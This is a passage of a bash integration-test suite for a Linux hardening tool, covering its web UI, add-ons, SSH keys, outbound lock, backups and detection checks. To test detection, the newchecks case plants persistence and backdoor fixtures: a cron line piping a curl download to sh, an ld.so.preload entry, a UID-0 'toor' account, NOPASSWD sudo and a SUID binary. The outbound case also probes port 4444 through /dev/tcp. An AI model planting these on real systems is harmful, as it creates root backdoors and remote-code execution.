[ "$(code_of -b $J -H "Origin: $B" -d "csrf=$CSRF" $B/confirm)" = 404 ] || fail "UI offers confirm"
[ "$(code_of -b $J -H "Origin: $B" -d "csrf=$CSRF" $B/check)" = 303 ] || fail "check did not finish"
for p in / /fixes /monitor /addons /traps /updates /history /settings /emergency; do
  curl -s -b $J $B$p -o /tmp/ui-page$(echo $p | tr / _).html
  grep -q 'Guard' /tmp/ui-page$(echo $p | tr / _).html || fail "page $p empty"
done
grep -q 'to fix' /tmp/ui-page_.html || fail "overview has no 'to fix'"
grep -q '<h2>Must' /tmp/ui-page_fixes.html || fail "fixes has no Must group"
grep -q 'Safe login' /tmp/ui-page_addons.html || fail "add-ons page has no catalog"
grep -q 'Decoy secret files' /tmp/ui-page_traps.html || fail "traps page empty"
grep -q 'Linux updates' /tmp/ui-page_updates.html || fail "updates page empty"
grep -q 'Machine-speed alarm' /tmp/ui-page_monitor.html || fail "monitor lacks the machine-speed card"
grep -q 'Use an AI assistant' /tmp/ui-page_settings.html || fail "settings lacks the assistant card"
grep -q 'never run .guard apply' /tmp/ui-page_settings.html || fail "assistant text lacks the apply rule"
# The page may never offer the owner-only commands as buttons or routes.
for r in /apply /confirm /undo-all /fix/confirm; do
  [ "$(code_of -b $J -H "Origin: $B" -d "csrf=$CSRF" $B$r)" = 404 ] || fail "route $r exists"
done
sys_before=$(find /etc/sysctl.d -type f 2>/dev/null | sort | xargs -r sha256sum | sha256sum)
plan=$(curl -s -b $J -H "Origin: $B" -d "csrf=$CSRF&module=kernel.sysctl" $B/fix/plan)
echo "$plan" | grep -q 'Apply these changes' || { echo "$plan" | head -30; fail "no plan page"; }
HASH=$(echo "$plan" | sed -n 's/.*name="hash" value="\([0-9a-f]*\)".*/\1/p' | head -1)
[ -n "$HASH" ] || fail "no plan hash"
[ "$(curl -s -b $J -H "Origin: $B" -d "csrf=$CSRF&module=kernel.sysctl&hash=0000" $B/fix/apply | grep -c 'plan changed')" -ge 1 ] || fail "stale plan accepted"
res=$(curl -s -b $J -H "Origin: $B" -d "csrf=$CSRF&module=kernel.sysctl&hash=$HASH" $B/fix/apply)
echo "$res" > /tmp/ui-apply.html
echo "$res" | grep -q '<h1>Done</h1>' || { echo "$res" | sed 's/<[^>]*>/ /g' | head -40; fail "apply not done"; }
sys_mid=$(find /etc/sysctl.d -type f 2>/dev/null | sort | xargs -r sha256sum | sha256sum)
[ "$sys_mid" != "$sys_before" ] || fail "apply changed nothing"
und=$(curl -s -b $J -H "Origin: $B" -d "csrf=$CSRF" $B/undo)
echo "$und" | grep -q '<h1>Done</h1>' || { echo "$und" | sed 's/<[^>]*>/ /g' | head -30; fail "undo not done"; }
sys_after=$(find /etc/sysctl.d -type f 2>/dev/null | sort | xargs -r sha256sum | sha256sum)
[ "$sys_after" = "$sys_before" ] || fail "undo did not restore sysctl.d"
curl -s -b $J $B/history | grep -q 'kernel\|txn\|rolled\|applied\|history' || fail "history empty"
kill $(pgrep -f 'guard ui') 2>/dev/null || true
echo "UI OK"
UI
  run_remote "$tmp/ui-test.sh" | tee "$REPORT/ui.txt"
  grep -q '^UI OK' "$REPORT/ui.txt" || die "ui case failed"
  mkdir -p "$REPORT/ui-pages"
  for f in _ _fixes _monitor _addons _traps _updates _history _settings _emergency; do
    vm sudo cat /tmp/ui-page$f.html >"$REPORT/ui-pages/page$f.html" 2>/dev/null || true
  done
}

case_addon() {
  # Add-on installer through the real UI over HTTP: plan, install CrowdSec, see a block, unblock, remove.
  cat >"$tmp/addon-test.sh" <<'AD'
#!/bin/bash
set -u
fail() { echo "ADDONFAIL: $*"; grep -A40 -- "--- journal" /var/lib/guard/addons/crowdsec.log 2>/dev/null | cut -c1-220 | head -45; tail -6 /var/lib/guard/addons/crowdsec.log 2>/dev/null | cut -c1-200; exit 1; }
code_of() { curl -s -o /dev/null -w '%{http_code}' "$@"; }
pkill -f 'guard ui' 2>/dev/null || true
rm -f /run/guard-ui.sock
setsid nohup guard ui --port 7420 >/tmp/ui.out 2>&1 </dev/null &
for i in $(seq 1 30); do grep -q 'enter?code=' /tmp/ui.out && break; sleep 1; done
CODE=$(sed -n 's/.*enter?code=\([0-9a-f]*\).*/\1/p' /tmp/ui.out | head -1)
B=http://127.0.0.1:7420; J=/tmp/ad-jar; rm -f $J
[ "$(code_of -c $J "$B/enter?code=$CODE")" = 303 ] || fail "login"
CSRF=$(curl -s -b $J $B/addons | sed -n 's/.*name="csrf" value="\([0-9a-f]*\)".*/\1/p' | head -1)
[ -n "$CSRF" ] || fail "no csrf"
post() { curl -s -b $J -H "Origin: $B" -d "csrf=$CSRF&$1" "$B$2"; }
curl -s -b $J $B/addons | grep -q 'Shared attacker blocklist' || fail "no CrowdSec row"
which cscli >/dev/null 2>&1 && fail "cscli already present before install"
plan=$(post "id=crowdsec&action=install" /addon/plan)
echo "$plan" | grep -q 'Install it now' || { echo "$plan" | sed 's/<[^>]*>/ /g' | head -30; fail "no plan page"; }
echo "$plan" | grep -q 'cd5729fe6f95d29efc48f1cfe63e0d4a3088506cf99f3cf74b572c4b70429980' || fail "plan does not show the pinned key hash"
HASH=$(echo "$plan" | sed -n 's/.*name="hash" value="\([0-9a-f]*\)".*/\1/p' | head -1)
[ -n "$HASH" ] || fail "no hash"
post "id=crowdsec&action=install&hash=0000" /addon/run | grep -q 'plan changed' || fail "stale plan accepted"
post "id=rm-rf&action=install&hash=$HASH" /addon/run | grep -q 'Not started' || fail "unknown add-on accepted"
[ "$(code_of -b $J -H "Origin: $B" -d "csrf=$CSRF&id=crowdsec&action=install&hash=$HASH" $B/addon/run)" = 303 ] || fail "install did not start"
curl -s -b $J $B/addons | grep -q 'Installing' || fail "page does not show Installing"
for i in $(seq 1 120); do
  curl -s -b $J $B/addons > /tmp/ad-addons.html
  grep -q 'Installing' /tmp/ad-addons.html || break
  sleep 5
done
grep -q 'class="st ok"> *On' /tmp/ad-addons.html || { sed 's/<[^>]*>/ /g' /tmp/ad-addons.html | grep -i -A3 crowdsec | head -20; fail "CrowdSec not shown as On"; }
systemctl is-active crowdsec >/dev/null || fail "crowdsec service not active"
for i in $(seq 1 20); do systemctl is-active crowdsec-firewall-bouncer >/dev/null && break; sleep 3; done
systemctl is-active crowdsec-firewall-bouncer >/dev/null || { systemctl status crowdsec-firewall-bouncer --no-pager 2>&1 | tail -12; journalctl -u crowdsec-firewall-bouncer --no-pager -n 25 2>&1 | tail -25; ls /etc/crowdsec/bouncers/ 2>&1; fail "bouncer not active"; }
cscli decisions add --ip 203.0.113.50 --duration 10m --reason guard-test >/dev/null || fail "cannot add test decision"
curl -s -b $J $B/monitor | grep -q '203.0.113.50' || fail "block not shown on Monitor"
curl -s -b $J $B/ | grep -q '1 address blocked' || fail "Overview tile does not show the block"
post "id=crowdsec&ip=203.0.113.50" /addon/unblock >/dev/null
curl -s -b $J $B/monitor | grep -q '203.0.113.50' && fail "block still listed after Unblock"
post "id=crowdsec&ip=not-an-ip" /addon/unblock | grep -q 'Not unblocked' || fail "bad ip accepted"
# Updates page: step CrowdSec back one version, then update and go back through the UI.
curl -s -b $J $B/updates | grep -q 'Linux updates' || fail "no Updates page"
OLD=$(apt-cache madison crowdsec | awk 'NR==2{print $3}')
NEW=$(dpkg-query -W -f='${Version}' crowdsec)
if [ -n "$OLD" ] && [ "$OLD" != "$NEW" ]; then
  apt-get install -y --allow-downgrades crowdsec=$OLD >/dev/null 2>&1 || fail "cannot step crowdsec back to $OLD"
  [ "$(dpkg-query -W -f='${Version}' crowdsec)" = "$OLD" ] || fail "downgrade did not stick"
  curl -s -b $J $B/updates | grep -q 'Update CrowdSec' || fail "Updates page does not offer the update"
  run_job() { # action, word shown while working
    plan=$(post "id=crowdsec&action=$1" /addon/plan)
    H=$(echo "$plan" | sed -n 's/.*name="hash" value="\([0-9a-f]*\)".*/\1/p' | head -1)
    [ -n "$H" ] || { echo "$plan" | sed 's/<[^>]*>/ /g' | head; fail "no plan for $1"; }
    [ "$(code_of -b $J -H "Origin: $B" -d "csrf=$CSRF&id=crowdsec&action=$1&hash=$H" $B/addon/run)" = 303 ] || fail "$1 did not start"
    for i in $(seq 1 90); do
      curl -s -b $J $B/addons > /tmp/ad-addons.html
      grep -q "$2" /tmp/ad-addons.html || break
      sleep 4
    done
  }
  run_job update 'Updating'
  [ "$(dpkg-query -W -f='${Version}' crowdsec)" = "$NEW" ] || { tail -15 /var/lib/guard/addons/crowdsec.log; fail "update did not reach $NEW (got $(dpkg-query -W -f='${Version}' crowdsec))"; }
  systemctl is-active crowdsec >/dev/null || fail "crowdsec not running after update"
  grep -q "crowdsec=$OLD" /var/lib/guard/addons/crowdsec.prev || fail "previous version not recorded"
  curl -s -b $J $B/updates | grep -q 'Go back to that version' || fail "no go-back button"
  run_job rollback 'Going back'
  [ "$(dpkg-query -W -f='${Version}' crowdsec)" = "$OLD" ] || { tail -15 /var/lib/guard/addons/crowdsec.log; fail "rollback did not reach $OLD"; }
  systemctl is-active crowdsec >/dev/null || fail "crowdsec not running after rollback"
  echo "UPDATE+ROLLBACK OK $OLD <-> $NEW"
else
  echo "UPDATE+ROLLBACK SKIPPED: repository offers only $NEW"
fi
# Removal through the UI.
plan=$(post "id=crowdsec&action=remove" /addon/plan)
HASH=$(echo "$plan" | sed -n 's/.*name="hash" value="\([0-9a-f]*\)".*/\1/p' | head -1)
[ "$(code_of -b $J -H "Origin: $B" -d "csrf=$CSRF&id=crowdsec&action=remove&hash=$HASH" $B/addon/run)" = 303 ] || fail "remove did not start"
for i in $(seq 1 60); do
  curl -s -b $J $B/addons > /tmp/ad-addons.html
  grep -q 'Removing' /tmp/ad-addons.html || break
  sleep 5
done
which cscli >/dev/null 2>&1 && fail "cscli still present after remove"
[ -e /etc/apt/sources.list.d/crowdsec_crowdsec.list ] && fail "repo file left behind"
[ -e /usr/share/keyrings/crowdsec.asc ] && fail "key left behind"
grep -q 'Not installed' /tmp/ad-addons.html || fail "row not back to Not installed"
# History lists every add-on change, on the page and on the command line.
curl -s -b $J $B/history > /tmp/ad-history.html
for w in "install crowdsec: done" "update crowdsec: done" "rollback crowdsec: done" "remove crowdsec: done"; do
  grep -q "$w" /tmp/ad-history.html || fail "history page lacks: $w"
  guard history | grep -q "$w" || fail "guard history lacks: $w"
done
kill $(pgrep -f 'guard ui') 2>/dev/null || true
echo "ADDON OK"
AD
  run_remote "$tmp/addon-test.sh" | tee "$REPORT/addon.txt"
  grep -q '^ADDON OK' "$REPORT/addon.txt" || die "addon case failed"
}

case_watchsvc() {
  # Watcher as a real systemd service: install, runs, restarts after a kill, survives nothing else, remove.
  cat >"$tmp/watchsvc-test.sh" <<'WS'
#!/bin/bash
set -u
fail() { echo "WSFAIL: $*"; systemctl status guard-watch --no-pager 2>&1 | tail -12; journalctl -u guard-watch --no-pager -n 15 2>&1 | tail -15; exit 1; }
[ -e /etc/systemd/system/guard-watch.service ] && fail "unit present before install"
guard watch-service status | grep -q '"installed":false' || fail "status before install"
guard watch-service install || fail "install"
systemctl is-active guard-watch >/dev/null || fail "not active after install"
systemctl is-enabled guard-watch >/dev/null || fail "not enabled"
for i in $(seq 1 20); do [ -s /var/lib/guard/watch-heartbeat ] && break; sleep 1; done
guard watch-service status | grep -q '"active":true' || fail "status after install"
PID=$(systemctl show -p MainPID --value guard-watch)
kill -9 "$PID"
for i in $(seq 1 40); do
  NEW=$(systemctl show -p MainPID --value guard-watch)
  [ "$NEW" != "$PID" ] && [ "$NEW" != 0 ] && systemctl is-active guard-watch >/dev/null && break; sleep 1
done
[ "$NEW" != "$PID" ] && [ "$NEW" != 0 ] || fail "not restarted after kill"
guard watch-service remove || fail "remove"
[ -e /etc/systemd/system/guard-watch.service ] && fail "unit left behind"
systemctl is-active guard-watch >/dev/null 2>&1 && fail "still running after remove"
guard watch-service status | grep -q '"installed":false' || fail "status after remove"
# A binary that others can write to is refused.
cp /usr/local/bin/guard /tmp/guard-bad; chmod 777 /tmp/guard-bad
/tmp/guard-bad watch-service install | grep -q 'not owned by root' || fail "unsafe binary accepted"
[ -e /etc/systemd/system/guard-watch.service ] && fail "unit written for unsafe binary"
echo "WS OK"
WS
  run_remote "$tmp/watchsvc-test.sh" | tee "$REPORT/watchsvc.txt"
  grep -q '^WS OK' "$REPORT/watchsvc.txt" || die "watchsvc case failed"
}

case_aide() {
  cat >"$tmp/aide-test.sh" <<'AI'
#!/bin/bash
set -u
fail() { echo "AIFAIL: $*"; tail -25 /var/lib/guard/addons/aide.log 2>/dev/null; exit 1; }
guard addon plan install aide | grep -q "aideinit" || fail "plan"
guard addon run install aide || fail "install"
grep -q "^ok" /var/lib/guard/addons/aide.result || fail "install result"
[ -x /usr/bin/aide ] || fail "aide missing"
A1=$(guard addon data aide); echo "$A1" | head -12; echo "$A1" | head -1 | grep -q "No file changed" || fail "fresh snapshot should be clean"
echo x > /etc/guard-aide-probe
A2=$(guard addon data aide); echo "$A2" | head -12; echo "$A2" | head -1 | grep -q "Some files changed" || fail "change not seen"
echo "$A2" | grep -q guard-aide-probe || fail "changed file not named"
guard addon accept aide | grep -q "normal state" || fail "accept"
A3=$(guard addon data aide); echo "$A3" | head -1 | grep -q "No file changed" || { echo "$A3"; aide --check 2>&1 | grep -A6 'Added entries:' | tail -8; fail "still dirty after accept"; }
rm -f /etc/guard-aide-probe
guard addon run remove aide || fail "remove"
[ -x /usr/bin/aide ] && fail "aide left behind"
guard history | grep -q "install aide: done" || fail "history"
echo "AI OK"
AI
  run_remote "$tmp/aide-test.sh" | tee "$REPORT/aide.txt"
  grep -q '^AI OK' "$REPORT/aide.txt" || die "aide case failed"
}

case_keys() {
  cat >"$tmp/keys-test.sh" <<'KY'
#!/bin/bash
set -u
fail() { echo "KYFAIL: $*"; exit 1; }
useradd -m -s /bin/bash -u 2345 tempuser || fail "useradd"; usermod -p '*' tempuser
rm -f /tmp/tk /tmp/tk.pub; ssh-keygen -q -t ed25519 -N "" -f /tmp/tk
PUB=$(cat /tmp/tk.pub)
guard keys add root 2 "$PUB" | grep -q "refused" || fail "root key accepted"
guard keys add tempuser 2 "command=x $PUB" | grep -qi "not accepted\|not valid" || true
OUT=$(guard keys add tempuser 2 "$PUB") || fail "add: $OUT"
ID=$(echo "$OUT" | awk '{print $3}')
F=/home/tempuser/.ssh/authorized_keys
[ "$(stat -c "%U %a" $F)" = "tempuser 600" ] || fail "file owner or mode"
grep -q "guard-temp-$ID" $F || fail "line missing"
guard keys list | grep -q "$ID  active" || fail "list"
SO="-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o BatchMode=yes -o IdentitiesOnly=yes -i /tmp/tk"
su -s /bin/bash -c true tempuser || true
ssh $SO tempuser@127.0.0.1 "echo logged-in" 2>&1 | grep -q logged-in || fail "key login failed while valid"
ssh $SO -o ExitOnForwardFailure=yes -R 9998:127.0.0.1:22 tempuser@127.0.0.1 -N -f >/dev/null 2>&1 && { pkill -u root -f 'ssh .*-R 9998' ; fail "remote forwarding allowed"; }
# make it expired (past time) and confirm sshd refuses it
sed -i "s/expiry-time=\"[0-9]*Z\"/expiry-time=\"20200101000000Z\"/" $F
ssh $SO tempuser@127.0.0.1 "echo logged-in" 2>&1 | grep -q logged-in && fail "expired key still works"
guard keys list | grep -q "$ID  expired" || fail "list expired"
guard keys prune | grep -q "Removed 1" || fail "prune"
grep -q "guard-temp" $F && fail "line left after prune"
OUT=$(guard keys add tempuser 1 "$PUB"); ID2=$(echo "$OUT" | awk '{print $3}')
guard keys revoke "$ID2" | grep -q Removed || fail "revoke"
ssh $SO tempuser@127.0.0.1 "echo logged-in" 2>&1 | grep -q logged-in && fail "revoked key still works"
userdel -r tempuser 2>/dev/null
echo "KY OK"
KY
  run_remote "$tmp/keys-test.sh" | tee "$REPORT/keys.txt"
  grep -q '^KY OK' "$REPORT/keys.txt" || die "keys case failed"
}

case_outbound() {
  cat >"$tmp/outbound-test.sh" <<'OB'
#!/bin/bash
set -u
fail() { echo "OBFAIL: $*"; guard outbound off >/dev/null 2>&1; exit 1; }
GW=$(ip route | awk '/^default/ {print $3; exit}'); [ -n "$GW" ] || fail "no gateway"
[ "$(guard outbound status)" = off ] || fail "should start off"
guard outbound on | grep -q "Outgoing lock is on" || fail "on"
[ "$(guard outbound status)" = on ] || fail "status on"
guard outbound on | grep -q "already on" || fail "double on accepted"
# our own ssh session keeps working (this script is running over it) and a strange port is rejected
timeout 3 bash -c "echo > /dev/tcp/$GW/4444" 2>/dev/null
N=$(nft list table inet guard_outbound | grep -o 'packets [0-9]*' | awk '{print $2}' | tail -1)
[ "${N:-0}" -ge 1 ] || fail "strange port was not rejected (counter ${N:-none})"
# an ordinary port is not rejected by the lock
BEFORE=$N; timeout 3 bash -c "echo > /dev/tcp/$GW/443" 2>/dev/null
AFTER=$(nft list table inet guard_outbound | grep -o 'packets [0-9]*' | awk '{print $2}' | tail -1)
[ "$AFTER" = "$BEFORE" ] || fail "port 443 was rejected"
guard outbound off | grep -q "off" || fail "off"
nft list table inet guard_outbound >/dev/null 2>&1 && fail "table left behind"
guard outbound on 4444 | grep -q "plus TCP 4444" || fail "extra port"
guard outbound off >/dev/null
echo "OB OK"
OB
  run_remote "$tmp/outbound-test.sh" | tee "$REPORT/outbound.txt"
  grep -q '^OB OK' "$REPORT/outbound.txt" || die "outbound case failed"
}

case_https() {
  cat >"$tmp/https-test.sh" <<'HT'
#!/bin/bash
set -u
fail() { echo "HTFAIL: $*"; tail -25 /var/lib/guard/addons/caddy.log 2>/dev/null; exit 1; }
guard https add app.localhost 3000 | grep -q "not installed" || fail "add before install should refuse"
guard addon plan install caddy | grep -q "conf.d" || fail "plan"
guard addon run install caddy || fail "install"
grep -q "^ok" /var/lib/guard/addons/caddy.result || fail "install result"
[ -x /usr/bin/caddy ] || fail "caddy missing"
# nothing is served before a site is added
curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1:80/ | grep -q '^000$' || fail "default page is being served"
mkdir -p /srv/htapp; echo "hello-from-app" > /srv/htapp/index.html
(cd /srv/htapp && nohup python3 -m http.server 3000 --bind 127.0.0.1 >/dev/null 2>&1 &)
sleep 1
guard https add 'bad name.com' 3000 | grep -q "Use a name" || fail "bad name accepted"
guard https add app.localhost 22 | grep -q "Use the port" || fail "bad port accepted"
guard https add app.localhost 3000 | grep -q "Done" || fail "add"
guard https list | grep -q "app.localhost  ->  127.0.0.1:3000" || fail "list"
OK=0
for i in $(seq 1 30); do
  if curl -sk --resolve app.localhost:443:127.0.0.1 https://app.localhost/ | grep -q hello-from-app; then OK=1; break; fi; sleep 2
done
[ $OK = 1 ] || fail "https did not reach the app"
curl -sk -D - -o /dev/null --resolve app.localhost:443:127.0.0.1 https://app.localhost/ | grep -qi '^strict-transport-security' || fail "no HSTS header"
guard https remove app.localhost | grep -q "Removed" || fail "remove"
guard https list | grep -q "No sites" || fail "list after remove"
pkill -f "http.server 3000"; rm -rf /srv/htapp
guard addon run remove caddy || fail "remove addon"
[ -x /usr/bin/caddy ] && fail "caddy left behind"
echo "HT OK"
HT
  run_remote "$tmp/https-test.sh" | tee "$REPORT/https.txt"
  grep -q '^HT OK' "$REPORT/https.txt" || die "https case failed"
}

case_tools() {
  cat >"$tmp/tools-test.sh" <<'TL'
#!/bin/bash
set -u
fail() { echo "TLFAIL: $*"; exit 1; }
# secrets: lock, content untouched, restore
mkdir -p /srv/guardtest; echo "KEY=1" > /srv/guardtest/.env; chmod 644 /srv/guardtest/.env
guard secrets plan | grep -q "guardtest/.env  0644 -> 0600" || fail "plan"
H=$(guard secrets hash); guard secrets lock "$H" | grep -q "0644 -> 0600" || fail "lock"
[ "$(stat -c %a /srv/guardtest/.env)" = 600 ] || fail "mode not 600"
[ "$(cat /srv/guardtest/.env)" = "KEY=1" ] || fail "content changed"
guard secrets lock deadbeef | grep -q "plan changed" || fail "stale hash accepted"
guard secrets restore | grep -q "0600 -> 0644" || fail "restore"
[ "$(stat -c %a /srv/guardtest/.env)" = 644 ] || fail "mode not back"
rm -rf /srv/guardtest
# drill
guard drill | tee /tmp/drill.out; grep -q "PASS  Decoy files" /tmp/drill.out || fail "drill decoys"
guard decoys status | grep -q "\"drill_at\":[1-9]" || fail "drill result not recorded"
guard decoys status | grep -q "\"Decoy files\",\"pass\"" || fail "drill pass not recorded"
[ "$(stat -c %a /var/lib/guard/drill.last)" = 600 ] || fail "drill.last mode"
grep -q "PASS  Fake AI service" /tmp/drill.out || fail "drill fake ai"
# outside (from the VM to itself)
guard outside 127.0.0.1 | tee /tmp/outside.out; grep -Eq "ok +22 " /tmp/outside.out || fail "outside does not see ssh"
# panic: evidence, lock allowing our own ssh address, undo
guard panic evidence | grep -q "Evidence saved" || fail "evidence"
D=$(ls -d /var/lib/guard/evidence/*/ | head -1); [ -s "$D/processes.txt" ] && [ -s "$D/accounts-keys-config.txt" ] || fail "evidence files empty"
[ "$(stat -c %a "$D")" = 700 ] || fail "evidence not private"
ME=$(ss -tnH state established "( sport = :22 )" | awk '{print $4}' | head -1 | sed 's/:[0-9]*$//'); [ -n "$ME" ] || fail "no ssh address"
guard panic lock "$ME" 22 | grep -q Locked || fail "lock"
nft list table inet guard_panic >/dev/null || fail "table missing"
guard panic lock "$ME" 22 | grep -q "already locked" || fail "double lock"
guard panic undo | grep -q Unlocked || fail "undo"
nft list table inet guard_panic >/dev/null 2>&1 && fail "table left behind"
# tamper-evident history
mkdir -p /srv/guardtest2; echo K=1 > /srv/guardtest2/.env; chmod 644 /srv/guardtest2/.env
H=$(guard secrets hash); guard secrets lock "$H" >/dev/null; guard secrets restore >/dev/null; rm -rf /srv/guardtest2
guard history verify | tee /dev/stderr | grep -q "History is unbroken" || { cat /var/lib/guard/addons/history.log; fail "history should verify"; }
cp /var/lib/guard/addons/history.log /root/h.bak
sed -i '1s/^/x/' /var/lib/guard/addons/history.log
guard history verify | grep -q "History was changed" || fail "edit not found"
cp /root/h.bak /var/lib/guard/addons/history.log
guard history verify | grep -q "unbroken" || fail "restored history should verify"
head -n -1 /root/h.bak > /var/lib/guard/addons/history.log
guard history verify | grep -q "History was changed" || fail "cut end not found"
cp /root/h.bak /var/lib/guard/addons/history.log
echo "TL OK"
TL
  run_remote "$tmp/tools-test.sh" | tee "$REPORT/tools.txt"
  grep -q '^TL OK' "$REPORT/tools.txt" || die "tools case failed"
}

case_newchecks() {
  cat >"$tmp/newchecks-test.sh" <<'NC'
#!/bin/bash
set -u
fail() { echo "NCFAIL: $*"; rm -rf /var/www/html/.git /var/www/html/.env /tmp/guard-suid /etc/sudoers.d/99-guardtest; userdel -f toor 2>/dev/null; exit 1; }
st() { guard check --json 2>/dev/null | python3 -c "import sys,json; d=json.load(sys.stdin); print({f['id']:f['status'] for f in d['findings']}.get('$1','missing'))"; }
for id in EXP-WEB-001 WEB-001 CONT-001 ACCT-001 ACCT-002 CRON-001 FILE-001; do
  s=$(st $id); case "$s" in missing) fail "$id not reported";; esac
done
[ "$(st ACCT-001)" = pass ] || fail "ACCT-001 should start clean"
[ "$(st FILE-001)" = pass ] || fail "FILE-001 should start clean"
[ "$(st CONT-001)" = skip ] || [ "$(st CONT-001)" = pass ] || fail "CONT-001 without docker"
mkdir -p /var/www/html/.git /var/www/html; echo x > /var/www/html/.git/config; echo SECRET=1 > /var/www/html/.env
useradd -o -u 0 -M -s /usr/sbin/nologin toor
echo 'tester ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/99-guardtest; chmod 440 /etc/sudoers.d/99-guardtest
cp /bin/true /tmp/guard-suid; chmod 4755 /tmp/guard-suid
for id in EXP-WEB-001 ACCT-001 ACCT-002 FILE-001; do [ "$(st $id)" = fail ] || fail "$id did not fire"; done
guard check 2>/dev/null | grep -q "SECRET=1" && fail "a secret was printed"
rm -rf /var/www/html/.git /var/www/html/.env /tmp/guard-suid /etc/sudoers.d/99-guardtest; userdel -f toor 2>/dev/null
[ "$(st ACCT-001)" = pass ] || fail "ACCT-001 did not clear"
# tighten permissions fix: plan, apply, check clears, put back
[ -n "$(st FILE-002)" ] && [ "$(st FILE-002)" != missing ] || fail "FILE-002 not reported"
echo '17 * * * * root true' > /etc/cron.d/guard-perm; chmod 666 /etc/cron.d/guard-perm
guard perms plan | grep -q "/etc/cron.d/guard-perm  0666 -> 0644" || { guard perms plan; fail "perms plan"; }
H=$(guard perms hash); [ -n "$H" ] || fail "perms hash"
guard perms apply deadbeef | grep -q "changed since" || fail "wrong hash accepted"
guard perms apply "$H" | grep -q "0666 -> 0644" || fail "perms apply"
[ "$(stat -c %a /etc/cron.d/guard-perm)" = 644 ] || fail "mode not tightened"
[ "$(st CRON-001)" = pass ] || fail "CRON-001 did not clear after the fix"
guard perms restore | grep -q "0644 -> 0666" || fail "perms restore"
[ "$(stat -c %a /etc/cron.d/guard-perm)" = 666 ] || fail "mode not put back"
rm -f /etc/cron.d/guard-perm
guard history verify | grep -qi "unbroken\|intact\|ok" || fail "history after perms fix"
mkdir -p /etc/cron.d; echo '* * * * * root curl -s http://127.0.0.1:1/x | sh' > /etc/cron.d/guard-evil
echo "/lib/$(uname -m)-linux-gnu/libc.so.6" > /etc/ld.so.preload
useradd -m -s /bin/bash emptyu; passwd -d emptyu >/dev/null; mkdir -p /home/emptyu/.ssh; echo 'ssh-ed25519 AAAA x' > /home/emptyu/.ssh/authorized_keys; chmod 666 /home/emptyu/.ssh/authorized_keys
for id in PERS-001 PERS-002 ACCT-003 ACCT-005; do [ "$(st $id)" = fail ] || { rm -f /etc/cron.d/guard-evil /etc/ld.so.preload; userdel -rf emptyu 2>/dev/null; fail "$id did not fire"; }; done
rm -f /etc/cron.d/guard-evil /etc/ld.so.preload; userdel -rf emptyu 2>/dev/null
for id in PERS-001 PERS-002 ACCT-003 ACCT-005; do s=$(st $id); [ "$s" != fail ] || fail "$id did not clear"; done
# a password taken from a decoy file and presented to the fake AI service is recognised
guard decoys plant >/dev/null || fail "plant decoys"
SEC=$(grep '^DB_PASSWORD=' /var/www/.env.bak | cut -d= -f2)
[ -n "$SEC" ] || fail "no decoy secret"
(setpriv --reuid=65534 --regid=65534 --clear-groups guard trap-serve --port 18080 > /tmp/trap.out 2>/dev/null &) ; sleep 1
curl -s -m 3 http://127.0.0.1:18080/api/tags -H "Authorization: Bearer $SEC" >/dev/null
curl -s -m 3 http://127.0.0.1:18080/api/tags -H "Authorization: Bearer sk-not-from-here-123456" >/dev/null
sleep 1; pkill -f "trap-serve --port 18080"; guard decoys remove >/dev/null
[ "$(sed -n 1p /tmp/trap.out | awk -F'\t' '{print $6}')" = 1 ] || { cat /tmp/trap.out; fail "stolen secret not flagged"; }
[ "$(sed -n 2p /tmp/trap.out | awk -F'\t' '{print $6}')" = 0 ] || fail "a guess was flagged"
echo "NC OK"
NC
  run_remote "$tmp/newchecks-test.sh" | tee "$REPORT/newchecks.txt"
  grep -q '^NC OK' "$REPORT/newchecks.txt" || die "newchecks case failed"
}

case_auditlog() {
  cat >"$tmp/auditlog-test.sh" <<'AL'
#!/bin/bash
set -u
fail() { echo "ALFAIL: $*"; guard auditlog off >/dev/null 2>&1; exit 1; }
[ "$(guard auditlog status)" = off ] || fail "should start off"
guard auditlog on | grep -q "not installed" || fail "should say auditd is missing"
export DEBIAN_FRONTEND=noninteractive
apt-get update -qq >/dev/null 2>&1; apt-get install -y -qq auditd >/dev/null 2>&1 || fail "could not install auditd for the test"
systemctl start auditd 2>/dev/null; sleep 2
OUT=$(guard auditlog on 2>&1); echo "$OUT" | grep -q "is on" || { echo "$OUT"; fail "on"; }
[ "$(guard auditlog status)" = on ] || fail "status on"
auditctl -l | grep -q guard-exec || fail "rule not loaded"
guard watch --once >/dev/null
# a normal program outside the watched folders is not reported; one from /tmp is
/bin/true
cp /bin/true /tmp/.evil-tool; /tmp/.evil-tool
sleep 2
guard watch --once >/dev/null
guard webshell list | grep -q "/tmp/.evil-tool" || { guard webshell list | tail -5; fail "program run from /tmp not reported"; }
guard webshell list | grep -q "/bin/true" && fail "ordinary program reported"
N=$(guard webshell list | grep -c "/tmp/.evil-tool")
guard watch --once >/dev/null
[ "$(guard webshell list | grep -c '/tmp/.evil-tool')" = "$N" ] || fail "reported twice"
rm -f /tmp/.evil-tool
guard auditlog off | grep -q "is off" || fail "off"
auditctl -l | grep -q guard-exec && fail "rule still loaded"
echo "AL OK"
AL
  run_remote "$tmp/auditlog-test.sh" | tee "$REPORT/auditlog.txt"
  grep -q '^AL OK' "$REPORT/auditlog.txt" || die "auditlog case failed"
}

case_backup() {
  cat >"$tmp/backup-test.sh" <<'BK'
#!/bin/bash
set -u
fail() { echo "BKFAIL: $*"; tail -15 /var/lib/guard/addons/restic.log 2>/dev/null; exit 1; }
guard backup run | grep -q "not set up" || fail "run before setup should refuse"
guard addon run install restic || fail "install"
grep -q "^ok" /var/lib/guard/addons/restic.result || fail "install result"
[ -x /usr/bin/restic ] || fail "restic missing"
mkdir -p /srv/bk-data /srv/bk-repo-in; echo "important-one" > /srv/bk-data/a.txt; head -c 200000 /dev/urandom > /srv/bk-data/b.bin
guard backup setup /srv/bk-data/repo /srv/bk-data | grep -q "overlap" || fail "overlap should be refused"
guard backup setup relative /srv/bk-data | grep -q "full path" || fail "relative path accepted"
guard backup setup /mnt/bk-repo /srv/bk-data | grep -q "Backups are set up" || fail "setup"
[ "$(stat -c %a /var/lib/guard/backup/password)" = 600 ] || fail "password mode"
guard backup setup /mnt/other /srv/bk-data | grep -q "already set up" || fail "second setup accepted"
guard backup run | grep -q "Backup finished" || fail "run"
guard backup test | grep -q "Test restore passed" || fail "test"
guard backup status | grep -q "^backup .* ok" || fail "status backup"
guard backup status | grep -q "^test .* ok" || fail "status test"
ps aux | grep -q "[r]estic.*password" && fail "password on a command line"
